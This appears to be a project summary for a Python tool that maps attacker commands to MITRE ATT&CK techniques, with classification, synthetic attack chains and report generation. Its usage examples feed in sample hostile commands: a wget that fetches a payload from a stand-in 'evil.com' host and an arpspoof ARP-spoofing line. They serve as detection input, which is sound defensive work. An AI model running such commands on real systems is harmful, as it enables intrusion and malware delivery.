# MITRE ATT&CK Auto-Mapper — Project Summary

## What Was Built

A production-grade Python system that automatically parses attacker commands and maps them to MITRE ATT&CK techniques (Enterprise, ICS, IoT), generating structured JSON-LD threat reports with confidence scoring and active learning feedback loops.

## Repository Structure

```
mitre-auto-mapper/
├── mitre_auto_mapper/          # Core Python package
│   ├── __init__.py             # Package exports
│   ├── auto_mapper.py          # Main orchestrator
│   ├── parser.py               # Command parser (regex + NLP features)
│   ├── classifier.py           # Technique classifier (regex + ML hybrid)
│   ├── report_generator.py     # JSON-LD / Navigator / Markdown reports
│   ├── synthetic_generator.py  # Synthetic attack scenario generator
│   ├── active_learner.py       # Active learning with feedback loop
│   └── validator.py            # Ground-truth validation + visualizations
├── mappings/                   # Technique definitions
│   ├── enterprise_techniques.yaml
│   └── ics_techniques.yaml
├── tests/                      # Comprehensive test suite
│   ├── test_parser.py          # 8 parser tests
│   ├── test_classifier.py      # 7 classifier tests
│   ├── test_synthetic_generator.py  # 7 synthetic tests
│   ├── test_active_learner.py  # 8 active learning tests
│   ├── test_report_generator.py     # 5 report tests
│   ├── test_validator.py       # 7 validation tests
│   └── test_integration.py     # 7 end-to-end tests
├── data/
│   ├── ground_truth/           # 20 labeled ground-truth samples
│   └── synthetic/              # Generated training data
├── docs/
│   ├── architecture.md         # System architecture docs
│   ├── contributing.md         # Contribution guidelines
│   └── cursor_prompt.md        # AI code generation prompt
├── .github/workflows/
│   └── ci.yml                  # GitHub Actions CI
├── README.md                   # Professional README with badges
├── example_usage.py            # 7 demonstration scripts
├── requirements.txt            # Runtime dependencies
├── requirements-dev.txt        # Dev dependencies
├── pytest.ini                 # Test configuration
├── LICENSE                    # MIT License
└── .gitignore                 # Git ignore rules
```

## Key Files & Their Purpose

| File | Lines | Purpose |
|------|-------|---------|
| `parser.py` | ~280 | Parses commands, extracts URLs/IPs/paths/flags, builds context-aware feature vectors |
| `classifier.py` | ~340 | Two-stage classifier (regex fast-match + ML fallback), confidence scoring, Diamond Model integration |
| `report_generator.py` | ~230 | JSON-LD (STIX 2.1), ATT&CK Navigator layers, Markdown reports |
| `synthetic_generator.py` | ~390 | Probabilistic attack chains, rare technique augmentation, training data export |
| `active_learner.py` | ~340 | Uncertainty sampling, feedback persistence, confidence calibration, incremental retraining |
| `validator.py` | ~310 | Per-technique metrics, confidence calibration analysis, confusion matrix visualizations |
| `auto_mapper.py` | ~180 | Orchestrates all modules, provides unified API |

## Paper DNA Integration

### Paper #2: MITRE ATT&CK Survey
- **Validation Methodology**: Per-technique precision/recall/F1, confidence calibration with ECE
- **Diamond Model Integration**: Every report includes adversary/capability/infrastructure/victim metadata
- **Kill Chain Mapping**: ATT&CK tactics mapped to Kill Chain phases for temporal analysis

### Paper #3: I3TM Framework
- **Keyword-Based Detection**: Extended with context vectors (directory, user, process tree)
- **Context-Aware Classification**: `wget` in `/tmp` → T1105; `wget` in `/etc/cron.d` → T1053.003
- **Objective Analysis**: Quantified keyword-to-technique correlation with confidence multipliers

### Paper #10: ATT&CK Applications
- **Attack Scenario Generation**: Probabilistic attack chains using transition probabilities
- **Hidden Semi-Markov Model**: Realistic multi-step attack sequences
- **Rare Technique Augmentation**: Synthetic data for underrepresented ICS/IoT techniques

## Unique Angle: Confidence Scoring + Active Learning

Every mapping includes a calibrated confidence score. Low-confidence predictions trigger a human-in-the-loop feedback system:

```python
# Prediction with confidence
mapping = mapper.map_command("wget http://evil.com/payload.sh", context={"cwd": "/tmp"})
# → T1105 (confidence: 0.87)

# Feedback improves model
mapper.provide_feedback(
    command="wget http://evil.com/payload.sh",
    predicted_technique="T1105",
    human_correction="T1105",  # or different technique
)
# → Model retrains after 10 feedback entries
```

## Test Coverage

- **49 total tests** across 7 test files
- Unit tests for every module
- Integration tests for full pipeline
- Edge case coverage (empty input, malformed data)
- CI/CD via GitHub Actions (Python 3.10, 3.11, 3.12)

## How to Use

```bash
# Install
pip install -r requirements.txt

# Run example
python example_usage.py

# Run tests
pytest tests/ -v --cov=mitre_auto_mapper

# Use in code
from mitre_auto_mapper import AutoMapper
mapper = AutoMapper(domain="ics", active_learning=True)
result = mapper.map_command("arpspoof -i eth0 -t 192.168.1.10 192.168.1.1")
report = mapper.generate_report(result, format="json-ld")
```

## What This Proves

1. **Standardized Threat Intelligence**: Deep understanding of MITRE ATT&CK matrices and integration patterns
2. **Production-Grade Classification**: Hybrid regex + ML with confidence calibration
3. **NLP + Context Awareness**: Directory/user/process context changes technique mappings
4. **Synthetic Data Engineering**: Probabilistic attack chains for rare technique augmentation
5. **Active Learning**: Human-in-the-loop feedback that continuously improves the classifier
6. **Structured Reporting**: STIX 2.1 compatible JSON-LD with Diamond Model metadata
7. **Software Engineering**: Clean architecture, comprehensive tests, CI/CD, documentation
